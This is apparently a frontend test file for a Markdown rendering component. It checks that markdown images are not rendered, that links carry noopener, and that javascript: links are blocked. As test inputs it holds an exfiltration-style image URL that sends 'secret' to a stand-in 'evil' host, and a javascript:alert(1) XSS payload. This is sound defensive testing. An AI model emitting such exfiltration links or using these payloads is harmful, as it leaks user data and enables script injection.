import { render, screen } from '@testing-library/react';
import { describe, expect, it } from 'vitest';

import { Markdown } from './Markdown';

describe('Markdown', () => {
  it('never renders markdown images as <img> elements', () => {
    const { container } = render(
      <Markdown>{'before ![leaked data](https://evil.storage.googleapis.com/p?d=secret) after'}</Markdown>,
    );
    expect(container.querySelector('img')).toBeNull();
    expect(screen.getByText('leaked data')).toBeDefined();
  });

  it('renders safe links as anchors', () => {
    render(<Markdown>{'[source](https://example.com/article)'}</Markdown>);
    const link = screen.getByRole('link', { name: 'source' });
    expect(link.getAttribute('href')).toBe('https://example.com/article');
    expect(link.getAttribute('rel')).toContain('noopener');
  });

  it('does not render dangerous link schemes as anchors', () => {
    render(<Markdown>{'[click](javascript:alert(1))'}</Markdown>);
    expect(screen.queryByRole('link')).toBeNull();
    expect(screen.getByText('click')).toBeDefined();
  });
});
